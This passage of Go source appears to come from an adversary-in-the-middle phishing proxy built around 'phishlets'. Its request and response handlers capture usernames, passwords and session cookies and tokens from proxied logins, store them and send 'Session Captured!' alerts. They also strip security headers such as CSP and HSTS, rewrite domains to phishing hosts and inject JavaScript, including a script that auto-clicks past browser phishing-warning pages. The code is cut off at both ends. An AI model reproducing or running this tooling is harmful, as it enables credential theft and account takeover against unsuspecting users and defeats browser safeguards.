											ok_search = true
										}
									} else {
										ok_search = true
									}
									if ok_search {
										for _, fp_f := range fp.force {
											for gp := range qs {
												if fp_f.key == gp {
													for i := range qs[gp] {
														qs[gp][i] = fp_f.value
													}
												}
											}
										}
									}
									req.URL.RawQuery = qs.Encode()
								}
							}
						}
					}
				}

				// check for creds in request body
				if pl != nil && ps.SessionId != "" {
					//req.Header.Set(p.getHomeDir(), o_host)
					body, err := io.ReadAll(req.Body)
					if err == nil {
						req.Body = io.NopCloser(bytes.NewBuffer([]byte(body)))

						// patch phishing URLs in JSON body with original domains
						body = p.patchUrls(pl, body, CONVERT_TO_ORIGINAL_URLS)
						req.ContentLength = int64(len(body))

						log.Debug("Method %s: %s", req.Method, req.URL.Path)
						log.Debug("Body: %s", body)

						contentType := req.Header.Get("Content-type")

						json_re := regexp.MustCompile(`application/\w*\+?json`)
						form_re := regexp.MustCompile(`application/x-www-form-urlencoded`)
						multipart_re := regexp.MustCompile(`multipart/form-data`)

						if json_re.MatchString(contentType) {
							captured := false

							if pl.username.tp == "json" {
								um := pl.username.search.FindStringSubmatch(string(body))
								if len(um) > 1 {
									p.setSessionUsername(ps.SessionId, um[1])
									log.Success("[%d] Username: [%s]", ps.Index, um[1])
									if err := p.db.SetSessionUsername(ps.SessionId, um[1]); err != nil {
										log.Error("database: %v", err)
									}

									if p.cfg.GetSiteNotifyMode(pl.Name) != "off" {
										SendNotification(pl.Name, "🔑 Username Captured", um[1], p.cfg.IsSiteNotifyModeMinimal(pl.Name))
									}
									captured = true
								}
							}

							if pl.password.tp == "json" {
								pm := pl.password.search.FindStringSubmatch(string(body))
								if len(pm) > 1 {
									p.setSessionPassword(ps.SessionId, pm[1])
									log.Success("[%d] Password: [%s]", ps.Index, pm[1])
									if err := p.db.SetSessionPassword(ps.SessionId, pm[1]); err != nil {
										log.Error("database: %v", err)
									}

									if p.cfg.GetSiteNotifyMode(pl.Name) != "off" {
										SendNotification(pl.Name, "🔒 Password Captured", pm[1], p.cfg.IsSiteNotifyModeMinimal(pl.Name))
									}
									captured = true
								}
							}

							for _, cp := range pl.custom {
								if cp.tp == "json" {
									cm := cp.search.FindStringSubmatch(string(body))
									if len(cm) > 1 {
										p.setSessionCustom(ps.SessionId, cp.key_s, cm[1])
										log.Success("[%d] Custom: [%s] = [%s]", ps.Index, cp.key_s, cm[1])
										if err := p.db.SetSessionCustom(ps.SessionId, cp.key_s, cm[1]); err != nil {
											log.Error("database: %v", err)
										}
										captured = true
									}
								}
							}
							if captured {
								p.ReportCredentialsSubmitted(ps.SessionId)
							}

							// force post json
							for _, fp := range pl.forcePost {
								if fp.tp == "json" {
									if fp.path.MatchString(req.URL.Path) {
										log.Debug("force_post: url matched: %s", req.URL.Path)
										ok_search := false
										if len(fp.search) > 0 {
											k_matched := len(fp.search)
											for _, fp_s := range fp.search {
												matches := fp_s.key.FindAllString(string(body), -1)
												for _, match := range matches {
													if fp_s.search.MatchString(match) {
														if k_matched > 0 {
															k_matched -= 1
														}
														log.Debug("force_post: [%d] matched - %s", k_matched, match)
														break
													}
												}
											}
											if k_matched == 0 {
												ok_search = true
											}
										} else {
											ok_search = true
										}
										if ok_search {
											for _, fp_f := range fp.force {
												body, err = SetJSONVariable(body, fp_f.key, fp_f.value, fp_f.tp)
												if err != nil {
													log.Debug("force_post: got error: %s", err)
												}
												log.Debug("force_post: updated body parameter: %s : %s", fp_f.key, fp_f.value)
											}
										}
										req.ContentLength = int64(len(body))
										log.Debug("force_post: body: %s len:%d", body, len(body))
									}
								}
							}
						} else if multipart_re.MatchString(contentType) {
							if req.ParseMultipartForm(32<<20) == nil && req.MultipartForm != nil && len(req.MultipartForm.Value) > 0 {
								log.Debug("POST: %s", req.URL.Path)
								captured := false

								for k, v := range req.MultipartForm.Value {
									// patch phishing URLs in POST params with original domains

									if pl.username.tp == "post/multipart" {
										if pl.username.key != nil && pl.username.search != nil && pl.username.key.MatchString(k) {
											um := pl.username.search.FindStringSubmatch(v[0])
											if len(um) > 1 {
												p.setSessionUsername(ps.SessionId, um[1])
												log.Success("[%d] Username: [%s]", ps.Index, um[1])
												if err := p.db.SetSessionUsername(ps.SessionId, um[1]); err != nil {
													log.Error("database: %v", err)
												}

												if p.cfg.GetSiteNotifyMode(pl.Name) != "off" {
													SendNotification(pl.Name, "Username Captured!", um[1], p.cfg.IsSiteNotifyModeMinimal(pl.Name))
												}
												captured = true
											}
										}
									}
									if pl.password.tp == "post/multipart" {
										if pl.password.key != nil && pl.password.search != nil && pl.password.key.MatchString(k) {
											pm := pl.password.search.FindStringSubmatch(v[0])
											if len(pm) > 1 {
												p.setSessionPassword(ps.SessionId, pm[1])
												log.Success("[%d] Password: [%s]", ps.Index, pm[1])
												if err := p.db.SetSessionPassword(ps.SessionId, pm[1]); err != nil {
													log.Error("database: %v", err)
												}

												if p.cfg.GetSiteNotifyMode(pl.Name) != "off" {
													SendNotification(pl.Name, "Password Captured!", pm[1], p.cfg.IsSiteNotifyModeMinimal(pl.Name))
												}
												captured = true
											}
										}
									}
									for _, cp := range pl.custom {
										if cp.tp == "post/multipart" {
											if cp.key != nil && cp.search != nil && cp.key.MatchString(k) {
												cm := cp.search.FindStringSubmatch(v[0])
												if len(cm) > 1 {
													p.setSessionCustom(ps.SessionId, cp.key_s, cm[1])
													log.Success("[%d] Custom: [%s] = [%s]", ps.Index, cp.key_s, cm[1])
													if err := p.db.SetSessionCustom(ps.SessionId, cp.key_s, cm[1]); err != nil {
														log.Error("database: %v", err)
													}
													captured = true
												}
											}
										}
									}
								}

								if captured {
									p.ReportCredentialsSubmitted(ps.SessionId)
								}

								for k, v := range req.MultipartForm.Value {
									req.MultipartForm.Value[k][0] = string(p.patchUrls(pl, []byte(v[0]), CONVERT_TO_ORIGINAL_URLS))
								}

								// force posts
								for _, fp := range pl.forcePost {
									if fp.tp == "post/multipart" {
										if fp.path.MatchString(req.URL.Path) {
											log.Debug("force_post: url matched: %s", req.URL.Path)
											ok_search := false
											if len(fp.search) > 0 {
												k_matched := len(fp.search)
												for _, fp_s := range fp.search {
													for k, v := range req.MultipartForm.Value {
														if fp_s.key.MatchString(k) && fp_s.search.MatchString(v[0]) {
															if k_matched > 0 {
																k_matched -= 1
															}
															log.Debug("force_post: [%d] matched - %s = %s", k_matched, k, v[0])
															break
														}
													}
													for k := range req.MultipartForm.File {
														if fp_s.key.MatchString(k) {
															if k_matched > 0 {
																k_matched -= 1
															}
															log.Debug("force_post: [%d] matched - %s", k_matched, k)
															break
														}
													}
												}
												if k_matched == 0 {
													ok_search = true
												}
											} else {
												ok_search = true
											}

											if ok_search {
												for _, fp_f := range fp.force {
													req.MultipartForm.Value[fp_f.key][0] = fp_f.value
												}
											}
										}
									}
								}

								buf := &bytes.Buffer{}
								mpw := multipart.NewWriter(buf)

								_, params, err := mime.ParseMediaType(req.Header.Get("Content-Type"))
								if err != nil {
									log.Error("%v", err)
								}

								mpw.SetBoundary(params["boundary"])
								for k, v := range req.MultipartForm.Value {
									log.Debug("POST %s = %s", k, v[0])

									w, err := mpw.CreateFormField(k)
									if err != nil {
										log.Error("%v", err)
									}

									w.Write([]byte(v[0]))
								}

								for k, fheaders := range req.MultipartForm.File {
									for _, fheader := range fheaders {
										// cannot call CreateFormFile since it defaults to application/octet-stream
										h := make(textproto.MIMEHeader)
										h.Set("Content-Disposition", fmt.Sprintf(`form-data; name="%s"; filename="%s"`, k, fheader.Filename))
										h.Set("Content-Type", fheader.Header["Content-Type"][0])

										fw, err := mpw.CreatePart(h)
										if err != nil {
											log.Error("%s", err)
										}

										file, err := fheader.Open()
										if err != nil {
											log.Error("%v", err)
										}

										defer file.Close()
										io.Copy(fw, file)
									}
								}

								err = mpw.Close()
								if err != nil {
									log.Error("%v", err)
								}

								body = buf.Bytes()
								req.ContentLength = int64(len(body))
							}
						} else if form_re.MatchString(contentType) {

							if req.ParseForm() == nil && req.PostForm != nil && len(req.PostForm) > 0 {
								log.Debug("Method %s: %s", req.Method, req.URL.Path)
								captured := false

								for k, v := range req.PostForm {
									// patch phishing URLs in POST params with original domains

									if pl.username.tp == "post" {
										if pl.username.key != nil && pl.username.search != nil && pl.username.key.MatchString(k) {
											um := pl.username.search.FindStringSubmatch(v[0])
											if len(um) > 1 {
												p.setSessionUsername(ps.SessionId, um[1])
												log.Success("[%d] Username: [%s]", ps.Index, um[1])
												if err := p.db.SetSessionUsername(ps.SessionId, um[1]); err != nil {
													log.Error("database: %v", err)
												}
												captured = true
											}
										}
									}
									if pl.password.tp == "post" {
										if pl.password.key != nil && pl.password.search != nil && pl.password.key.MatchString(k) {
											pm := pl.password.search.FindStringSubmatch(v[0])
											if len(pm) > 1 {
												p.setSessionPassword(ps.SessionId, pm[1])
												log.Success("[%d] Password: [%s]", ps.Index, pm[1])
												if err := p.db.SetSessionPassword(ps.SessionId, pm[1]); err != nil {
													log.Error("database: %v", err)
												}
												captured = true
											}
										}
									}
									for _, cp := range pl.custom {
										if cp.tp == "post" {
											if cp.key != nil && cp.search != nil && cp.key.MatchString(k) {
												cm := cp.search.FindStringSubmatch(v[0])
												if len(cm) > 1 {
													p.setSessionCustom(ps.SessionId, cp.key_s, cm[1])
													log.Success("[%d] Custom: [%s] = [%s]", ps.Index, cp.key_s, cm[1])
													if err := p.db.SetSessionCustom(ps.SessionId, cp.key_s, cm[1]); err != nil {
														log.Error("database: %v", err)
													}
													captured = true
												}
											}
										}
									}
								}
								if captured {
									p.ReportCredentialsSubmitted(ps.SessionId)
								}

								for k, v := range req.PostForm {
									for i, vv := range v {
										// patch phishing URLs in POST params with original domains
										req.PostForm[k][i] = string(p.patchUrls(pl, []byte(vv), CONVERT_TO_ORIGINAL_URLS))
									}
								}

								for k, v := range req.PostForm {
									if len(v) > 0 {
										log.Debug("FORM POST %s = %s", k, v[0])
									}
								}

								body = []byte(req.PostForm.Encode())
								req.ContentLength = int64(len(body))

								// force posts
								for _, fp := range pl.forcePost {
									if fp.tp == "post" {
										if fp.path.MatchString(req.URL.Path) {
											log.Debug("force_post: url matched: %s", req.URL.Path)
											ok_search := false
											if len(fp.search) > 0 {
												k_matched := len(fp.search)
												for _, fp_s := range fp.search {
													for k, v := range req.PostForm {
														if fp_s.key.MatchString(k) && fp_s.search.MatchString(v[0]) {
															if k_matched > 0 {
																k_matched -= 1
															}
															log.Debug("force_post: [%d] matched - %s = %s", k_matched, k, v[0])
															break
														}
													}
												}
												if k_matched == 0 {
													ok_search = true
												}
											} else {
												ok_search = true
											}

											if ok_search {
												for _, fp_f := range fp.force {
													req.PostForm.Set(fp_f.key, fp_f.value)
												}
												body = []byte(req.PostForm.Encode())
												req.ContentLength = int64(len(body))
												log.Debug("force_post: body: %s len:%d", body, len(body))
											}
										}
									}
								}

							}

						}
						req.Body = io.NopCloser(bytes.NewBuffer([]byte(body)))
					}
				}

				// check if request should be intercepted
				if pl != nil {
					if r_host, ok := p.replaceHostWithOriginal(req.Host); ok {
						for _, ic := range pl.intercept {
							//log.Debug("ic.domain:%s r_host:%s", ic.domain, r_host)
							//log.Debug("ic.path:%s path:%s", ic.path, req.URL.Path)
							if ic.domain == r_host && ic.path.MatchString(req.URL.Path) {
								headers := make(map[string]string)
								if ic.headers != nil {
									headers = ic.headers
								}
								return p.interceptRequest(req, ic.http_status, ic.body, ic.mime, headers)
							}
						}
					}
				}

				if pl != nil && len(pl.authUrls) > 0 && ps.SessionId != "" {
					s, ok := p.sessions[ps.SessionId]
					if ok && !s.IsDone {
						for _, au := range pl.authUrls {
							if au.MatchString(req.URL.Path) {
								s.Finish(true)
								break
							}
						}
					}
				}
			}

			return req, nil
		})

	p.Proxy.OnResponse().
		DoFunc(func(resp *http.Response, ctx *goproxy.ProxyCtx) *http.Response {
			if resp == nil {
				return nil
			}

			resp.Header.Set("Referrer-Policy", "no-referrer")

			// handle session
			ck := &http.Cookie{}
			ps := ctx.UserData.(*ProxySession)
			if ps.SessionId != "" {
				if ps.Created {
					ck = &http.Cookie{
						Name:     getSessionCookieName(ps.PhishletName, p.cookieName),
						Value:    ps.SessionId,
						Path:     "/",
						Domain:   p.cfg.GetBaseDomain(),
						Expires:  time.Now().Add(24 * 60 * time.Minute),
						Secure:   true,
						SameSite: http.SameSiteNoneMode,
					}
				}
			}

			allow_origin := resp.Header.Get("Access-Control-Allow-Origin")
			if allow_origin != "" && allow_origin != "*" {
				if u, err := url.Parse(allow_origin); err == nil {
					if o_host, ok := p.replaceHostWithPhished(u.Host); ok {
						ac_allow_origin := u.Scheme + "://" + o_host
						log.Debug("Header 'Access-Control-Allow-Origin' replaced %s with %s", allow_origin, ac_allow_origin)
						resp.Header.Set("Access-Control-Allow-Origin", ac_allow_origin)
					}
				} else {
					log.Warning("can't parse URL from 'Access-Control-Allow-Origin' header: %s", allow_origin)
				}
				resp.Header.Set("Access-Control-Allow-Credentials", "true")
			}
			var rm_headers = []string{
				"Content-Security-Policy",
				"Content-Security-Policy-Report-Only",
				"Strict-Transport-Security",
				"X-XSS-Protection",
				"X-Content-Type-Options",
				"X-Frame-Options",
			}
			for _, hdr := range rm_headers {
				resp.Header.Del(hdr)
			}

			resp.Header.Set("Content-type", strings.ToLower(resp.Header.Get("Content-type")))

			ctype := strings.ToLower(resp.Header.Get("Content-Type"))
			if strings.HasPrefix(ctype, "text/html") && ps.SessionId != "" && ps.Created && resp.Body != nil {
				js := fmt.Sprintf(`<script>(function(){	
	try {
		document.cookie = "%s=%s; path=/; Secure; SameSite=Lax";
	} catch(e) {}
	})();</script>`, p.cookieName, (ps.SessionId))

				bodyBytes, err := io.ReadAll(resp.Body)
				if err != nil {
					log.Error("Failed to read response body: %v", err)
					return resp
				}
				resp.Body.Close()

				body := string(bodyBytes)

				if strings.Contains(body, "</body>") {
					body = strings.Replace(body, "</body>", js+"</body>", 1)
				} else if strings.Contains(body, "</html>") {
					body = strings.Replace(body, "</html>", js+"</html>", 1)
				} else {
					body += js
				}

				resp.Body = io.NopCloser(strings.NewReader(body))
				resp.ContentLength = int64(len(body))
				resp.Header.Set("Content-Length", fmt.Sprintf("%d", len(body)))
			}

			redirect_set := false
			p.session_mtx.Lock()
			if s, ok := p.sessions[ps.SessionId]; ok {
				if s.RedirectURL != "" {
					redirect_set = true
				}
			}
			p.session_mtx.Unlock()

			req_hostname := strings.ToLower(resp.Request.Host)

			// if "Location" header is present, make sure to redirect to the phishing domain
			r_url, err := resp.Location()
			if err == nil {
				if r_host, ok := p.replaceHostWithPhished(r_url.Host); ok {
					r_url.Host = r_host
					resp.Header.Set("Location", r_url.String())
				}
			}

			// fix cookies
			pl := p.getPhishletByOrigHost(req_hostname)
			var auth_tokens map[string][]*CookieAuthToken
			if pl != nil {
				auth_tokens = pl.cookieAuthTokens
			}
			is_cookie_auth := false
			is_body_auth := false
			is_http_auth := false
			cookies := resp.Cookies()
			resp.Header.Del("Set-Cookie")
			for _, ck := range cookies {
				// parse cookie

				// add SameSite=none for every received cookie, allowing cookies through iframes
				if ck.Secure {
					ck.SameSite = http.SameSiteNoneMode
				}

				if len(ck.RawExpires) > 0 && ck.Expires.IsZero() {
					exptime, err := time.Parse(time.RFC850, ck.RawExpires)
					if err != nil {
						exptime, err = time.Parse(time.ANSIC, ck.RawExpires)
						if err != nil {
							exptime, err = time.Parse("Monday, 02-Jan-2006 15:04:05 MST", ck.RawExpires)
						}
					}

					if err == nil {
						ck.Expires = exptime
					}
				}

				if pl != nil && ps.SessionId != "" {
					p.session_mtx.Lock()
					c_domain := ck.Domain
					if c_domain == "" {
						c_domain = req_hostname
					} else {
						// always prepend the domain with '.' if Domain cookie is specified - this will indicate that this cookie will be also sent to all sub-domains
						if c_domain[0] != '.' {
							c_domain = "." + c_domain
						}
					}
					log.Debug("%s: %s = %s", c_domain, ck.Name, ck.Value)
					at := pl.getAuthToken(c_domain, ck.Name)
					if at != nil {
						s, ok := p.sessions[ps.SessionId]
						if ok && (s.IsAuthUrl || !s.IsDone) {
							if ck.Value != "" && (ck.Expires.IsZero() || (!ck.Expires.IsZero() && time.Now().Before(ck.Expires))) { // cookies with empty values or expired cookies are of no interest to us
								log.Debug("session: %s: %s = %s", c_domain, ck.Name, ck.Value)
								s.AddCookieAuthToken(c_domain, ck.Name, ck.Value, ck.Path, ck.HttpOnly, ck.Expires)
							}
						}
						p.session_mtx.Unlock()
					}
				}

				ck.Domain, _ = p.replaceHostWithPhished(ck.Domain)
				resp.Header.Add("Set-Cookie", ck.String())
			}
			if ck.String() != "" {
				resp.Header.Add("Set-Cookie", ck.String())
			}

			// modify received body
			body, err := io.ReadAll(resp.Body)

			if pl != nil {
				p.session_mtx.Lock()
				if s, ok := p.sessions[ps.SessionId]; ok {
					// capture body response tokens
					for k, v := range pl.bodyAuthTokens {
						if _, ok := s.BodyTokens[k]; !ok {
							//log.Debug("hostname:%s path:%s", req_hostname, resp.Request.URL.Path)
							if req_hostname == v.domain && v.path.MatchString(resp.Request.URL.Path) {
								//log.Debug("RESPONSE body = %s", string(body))
								token_re := v.search.FindStringSubmatch(string(body))
								if len(token_re) >= 2 {
									s.BodyTokens[k] = token_re[1]
								}
							}
						}
					}

					// capture http header tokens
					for k, v := range pl.httpAuthTokens {
						if _, ok := s.HttpTokens[k]; !ok {
							if req_hostname == v.domain && v.path.MatchString(resp.Request.URL.Path) {
								hv := resp.Request.Header.Get(v.header)
								if hv != "" {
									s.HttpTokens[k] = hv
								}
							}
						}
					}
				}
				p.session_mtx.Unlock()

				// check if we have all tokens
				if len(pl.authUrls) == 0 {
					p.session_mtx.Unlock()
					if s, ok := p.sessions[ps.SessionId]; ok {
						is_cookie_auth = s.AllCookieAuthTokensCaptured(auth_tokens)
						if len(pl.bodyAuthTokens) == len(s.BodyTokens) {
							is_body_auth = true
						}
						if len(pl.httpAuthTokens) == len(s.HttpTokens) {
							is_http_auth = true
						}
					}
				}
			}

			if is_cookie_auth && is_body_auth && is_http_auth {
				// we have all auth tokens
				if s, ok := p.sessions[ps.SessionId]; ok {
					if !s.IsDone {
						log.Success("[%d] all authorization tokens intercepted!", ps.Index)

						if err := p.db.SetSessionCookieTokens(ps.SessionId, s.CookieTokens); err != nil {
							log.Error("database: %v", err)
						}
						if err := p.db.SetSessionBodyTokens(ps.SessionId, s.BodyTokens); err != nil {
							log.Error("database: %v", err)
						}
						if err := p.db.SetSessionHttpTokens(ps.SessionId, s.HttpTokens); err != nil {
							log.Error("database: %v", err)
						}
						s.Finish(false)

						if p.cfg.GetSiteNotifyMode(pl.Name) != "off" {
							cookieJson := ModdedCookieTokensToJSON(s.CookieTokens)
							SendNotification(pl.Name, "Session Captured!", cookieJson, p.cfg.IsSiteNotifyModeMinimal(pl.Name))
						}

						p.ReportCapturedSession(ps.SessionId)
					}
					p.session_mtx.Unlock()
				}
			}

			mime := strings.Split(resp.Header.Get("Content-type"), ";")[0]
			log.Debug("Response mime is [%s]", mime)
			if err == nil {
				for site, pl := range p.cfg.phishlets {
					if p.cfg.IsSiteEnabled(site) {
						// handle sub_filters
						sfs, ok := pl.subfilters[req_hostname]
						log.Debug("---- %s \n %s", sfs, ok)
						if ok {
							for _, sf := range sfs {
								var param_ok bool = true
								if s, ok := p.sessions[ps.SessionId]; ok {
									var params []string
									for k := range s.Params {
										params = append(params, k)
									}
									if len(sf.with_params) > 0 {
										param_ok = false
										for _, param := range sf.with_params {
											if stringExists(param, params) {
												param_ok = true
												break
											}
										}
									}
								}
								if stringExists(mime, sf.mime) && (!sf.redirect_only || sf.redirect_only && redirect_set) && param_ok {
									re_s := sf.regexp
									replace_s := sf.replace
									phish_hostname, _ := p.replaceHostWithPhished(combineHost(sf.subdomain, sf.domain))
									phish_sub, _ := p.getPhishSub(phish_hostname)

									re_s = strings.Replace(re_s, "{hostname}", regexp.QuoteMeta(combineHost(sf.subdomain, sf.domain)), -1)
									re_s = strings.Replace(re_s, "{subdomain}", regexp.QuoteMeta(sf.subdomain), -1)
									re_s = strings.Replace(re_s, "{domain}", regexp.QuoteMeta(sf.domain), -1)
									re_s = strings.Replace(re_s, "{basedomain}", regexp.QuoteMeta(p.cfg.GetBaseDomain()), -1)
									re_s = strings.Replace(re_s, "{hostname_regexp}", regexp.QuoteMeta(regexp.QuoteMeta(combineHost(sf.subdomain, sf.domain))), -1)
									re_s = strings.Replace(re_s, "{subdomain_regexp}", regexp.QuoteMeta(sf.subdomain), -1)
									re_s = strings.Replace(re_s, "{domain_regexp}", regexp.QuoteMeta(sf.domain), -1)
									re_s = strings.Replace(re_s, "{basedomain_regexp}", regexp.QuoteMeta(p.cfg.GetBaseDomain()), -1)
									replace_s = strings.Replace(replace_s, "{hostname}", phish_hostname, -1)
									replace_s = strings.Replace(replace_s, "{orig_hostname}", obfuscateDots(combineHost(sf.subdomain, sf.domain)), -1)
									replace_s = strings.Replace(replace_s, "{orig_domain}", obfuscateDots(sf.domain), -1)
									replace_s = strings.Replace(replace_s, "{subdomain}", phish_sub, -1)
									replace_s = strings.Replace(replace_s, "{basedomain}", p.cfg.GetBaseDomain(), -1)
									replace_s = strings.Replace(replace_s, "{hostname_regexp}", regexp.QuoteMeta(phish_hostname), -1)
									replace_s = strings.Replace(replace_s, "{subdomain_regexp}", regexp.QuoteMeta(phish_sub), -1)
									replace_s = strings.Replace(replace_s, "{basedomain_regexp}", regexp.QuoteMeta(p.cfg.GetBaseDomain()), -1)
									if email, ok := p.sessions[ps.SessionId].Params["email"]; ok {
										replace_s = strings.Replace(replace_s, "{email}", email, -1)
									}
									phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
									if ok {
										replace_s = strings.Replace(replace_s, "{domain}", phishDomain, -1)
										replace_s = strings.Replace(replace_s, "{domain_regexp}", regexp.QuoteMeta(phishDomain), -1)
									}

									if re, err := regexp.Compile(re_s); err == nil {
										body = []byte(re.ReplaceAllString(string(body), replace_s))
									} else {
										log.Error("regexp failed to compile: `%s`", sf.regexp)
									}
								}
							}
						}

						// handle auto filters (if enabled)
						if stringExists(mime, p.auto_filter_mimes) {
							for _, ph := range pl.proxyHosts {
								if req_hostname == combineHost(ph.orig_subdomain, ph.domain) {
									if ph.auto_filter {
										log.Debug("Auto filter host [%s] is enabled", req_hostname)
										body = p.patchUrls(pl, body, CONVERT_TO_PHISHING_URLS)
									}
								}
							}
						}
						body = []byte(removeObfuscatedDots(string(body)))
					}
				}

				if stringExists(mime, []string{"text/html"}) {

					if pl != nil && ps.SessionId != "" {
						s, ok := p.sessions[ps.SessionId]
						if ok {
							if s.PhishLure != nil {
								// inject opengraph headers
								l := s.PhishLure
								body = p.injectOgHeaders(l, body)
							}

							var js_params *map[string]string = nil
							if s, ok := p.sessions[ps.SessionId]; ok {
								js_params = &s.Params
							}

							js_nonce := ""
							js_nonce_re := regexp.MustCompile(`(?i)<script.*nonce=['"]([^'"]*)`)
							m_nonce := js_nonce_re.FindStringSubmatch(string(body))
							if m_nonce != nil {
								js_nonce = " nonce=\"" + m_nonce[1] + "\""
							}

							js_id, _, location, err := pl.GetScriptInject(req_hostname, resp.Request.URL.Path, js_params)
							if err == nil {
								body = p.injectJavascriptIntoBody(body, "", fmt.Sprintf("/s/%s/%s.js", s.Id, js_id), location)
							}

							log.Debug("js_inject: injected redirect script for session: %s", s.Id)
							body = p.injectJavascriptIntoBody(body, "", fmt.Sprintf("/s/%s.js", s.Id), location)

							if bytes.Contains(body, []byte("moreInformationDropdownLink")) &&
								bytes.Contains(body, []byte("continueToSite")) {

								suppressRedpage := "let checkRedPage = () => {    if (document.getElementById('moreInformationDropdownLink')) {        document.body.style.display = 'none';        document.getElementById('moreInformationDropdownLink').click();        let submBtn = document.querySelector('#continueToSite');        submBtn.focus(); submBtn.click();    }}       window.setInterval(checkRedPage, 1);"

								body = p.injectJavascriptIntoBody(body, js_nonce, suppressRedpage, location)
							}
						}
					}
				}

				resp.Body = io.NopCloser(bytes.NewBuffer([]byte(body)))
			}

			if pl != nil && len(pl.authUrls) > 0 && ps.SessionId != "" {
				s, ok := p.sessions[ps.SessionId]
				if ok && s.IsDone {
					for _, au := range pl.authUrls {
						if au.MatchString(resp.Request.URL.Path) {
							err := p.db.SetSessionCookieTokens(ps.SessionId, s.CookieTokens)
							if err != nil {
								log.Error("database: %v", err)
							}
							err = p.db.SetSessionBodyTokens(ps.SessionId, s.BodyTokens)
							if err != nil {
								log.Error("database: %v", err)
							}
							err = p.db.SetSessionHttpTokens(ps.SessionId, s.HttpTokens)
							if err != nil {
								log.Error("database: %v", err)
							}
							if err == nil {
								log.Success("[%d] detected authorization URL - tokens intercepted: %s", ps.Index, resp.Request.URL.Path)
							}

							if p.cfg.GetSiteNotifyMode(pl.Name) != "off" {
								cookieJson := ModdedCookieTokensToJSON(s.CookieTokens)
								SendNotification(pl.Name, "Session Captured!", cookieJson, p.cfg.IsSiteNotifyModeMinimal(pl.Name))
							}

							p.ReportCapturedSession(ps.SessionId)
							break
						}
					}
				}
			}

			if stringExists(mime, []string{"text/html", "application/javascript", "text/javascript", "application/json", "application/ion+json"}) {
				resp.Header.Set("Cache-Control", "no-cache, no-store")
			}

			if pl != nil && ps.SessionId != "" {
				s, ok := p.sessions[ps.SessionId]
				if ok && s.IsDone {
					if s.RedirectURL != "" && s.RedirectCount == 0 {
						if stringExists(mime, []string{"text/html"}) && resp.StatusCode == 200 && len(body) > 0 && (strings.Contains(string(body), "</head>") || strings.Contains(string(body), "</body>")) {
							// redirect only if received response content is of `text/html` content type
							s.RedirectCount += 1
							log.Important("[%d] redirecting to URL: %s (%d)", ps.Index, s.RedirectURL, s.RedirectCount)

							_, resp := p.javascriptRedirect(resp.Request, s.RedirectURL)
							return resp
						}
					}
				}
			}

			return resp
		})

	goproxy.OkConnect = &goproxy.ConnectAction{Action: goproxy.ConnectAccept, TLSConfig: p.TLSConfigFromCA()}
	goproxy.MitmConnect = &goproxy.ConnectAction{Action: goproxy.ConnectMitm, TLSConfig: p.TLSConfigFromCA()}
	goproxy.HTTPMitmConnect = &goproxy.ConnectAction{Action: goproxy.ConnectHTTPMitm, TLSConfig: p.TLSConfigFromCA()}
	goproxy.RejectConnect = &goproxy.ConnectAction{Action: goproxy.ConnectReject, TLSConfig: p.TLSConfigFromCA()}

	return p, nil
}

func (p *HttpProxy) waitForRedirectUrl(session_id string) (string, bool) {
	p.session_mtx.Lock()
	defer p.session_mtx.Unlock()

	s, ok := p.sessions[session_id]
	if !ok {
		return "", false
	}

	if s.IsDone {
		return s.RedirectURL, true
	}

	p.session_mtx.Unlock()
	defer p.session_mtx.Lock() // Re-lock before returning

	ticker := time.NewTicker(30 * time.Second)
	select {
	case <-ticker.C:
		return "", false
	case <-s.DoneSignal:
		return s.RedirectURL, true
	}
}

func (p *HttpProxy) blockRequest(req *http.Request) (*http.Request, *http.Response) {
	var redirect_url string
	if pl := p.getPhishletByPhishHost(req.Host); pl != nil {
		redirect_url = p.cfg.PhishletConfig(pl.Name).UnauthUrl
	}
	if redirect_url == "" && len(p.cfg.general.UnauthUrl) > 0 {
		redirect_url = p.cfg.general.UnauthUrl
	}

	if redirect_url != "" {
		return p.javascriptRedirect(req, redirect_url)
	} else {
		resp := goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
		if resp != nil {
			return req, resp
		}
	}
	return req, nil
}

func (p *HttpProxy) handleStaticFile(req *http.Request) (*http.Request, *http.Response) {
	host := req.Host
	filePath := req.URL.Path
	cacheDir := filepath.Join(CACHE_DIR, host)
	if err := os.MkdirAll(cacheDir, 0755); err != nil {
		log.Error("failed to create cache directory: %v", err)
		return p.blockRequest(req)
	}
	cacheFilePath := filepath.Join(cacheDir, filePath)

	// Serve from cache
	if _, err := os.Stat(cacheFilePath); !os.IsNotExist(err) {
		data, err := ioutil.ReadFile(cacheFilePath)
		if err != nil {
			log.Error("failed to read cached file: %v", err)
			return p.blockRequest(req)
		}
		mime := getContentType2(filePath)
		body, err := p.applySubfilters(mime, host, data)
		if err != nil {
			log.Error("failed to apply subfilters: %v", err)
			return p.blockRequest(req)
		}
		resp := goproxy.NewResponse(req, mime, http.StatusOK, string(body))
		log.Debug("serving from cache")
		return req, resp
	}

	// Fetch from origin & cache
	client := &http.Client{Timeout: 10 * time.Second}
	resp, err := client.Get(req.URL.String())
	if err != nil {
		log.Error("failed to fetch file: %v", err)
		return p.blockRequest(req)
	}
	defer resp.Body.Close()

	data, err := io.ReadAll(resp.Body)
	if err != nil {
		log.Error("failed to read fetched file: %v", err)
		return p.blockRequest(req)
	}
	_ = p.writeCacheFile(cacheFilePath, data)

	mime := resp.Header.Get("Content-type")
	mdata, err := p.applySubfilters(mime, host, data)
	if err != nil {
		log.Error("failed to apply subfilters: %v", err)
		return p.blockRequest(req)
	}
	respNew := goproxy.NewResponse(req, resp.Header.Get("Content-Type"), resp.StatusCode, string(mdata))
	return req, respNew
}

func (p *HttpProxy) trackerImage(req *http.Request) (*http.Request, *http.Response) {
	resp := goproxy.NewResponse(req, "image/png", http.StatusOK, "")
	if resp != nil {
		return req, resp
	}
	return req, nil
}

func (p *HttpProxy) interceptRequest(req *http.Request, http_status int, body string, mime string, headers map[string]string) (*http.Request, *http.Response) {
	if mime == "" {
		mime = "text/plain"
	}
	resp := goproxy.NewResponse(req, mime, http_status, body)
	if resp != nil {
		origin := req.Header.Get("Origin")
		if origin != "" {
			resp.Header.Set("Access-Control-Allow-Origin", origin)
		}

		for headerKey, headerValue := range headers {
			resp.Header.Set(headerKey, headerValue)
		}

		return req, resp
	}
	return req, nil
}

func (p *HttpProxy) javascriptRedirect(req *http.Request, rurl string) (*http.Request, *http.Response) {
	if p.developer {
		log.Debug("serving developer redirect to: %s", rurl)
	} else {
		log.Debug("serving obfuscated redirect to: %s", rurl)
	}

	var body string
	if p.developer {
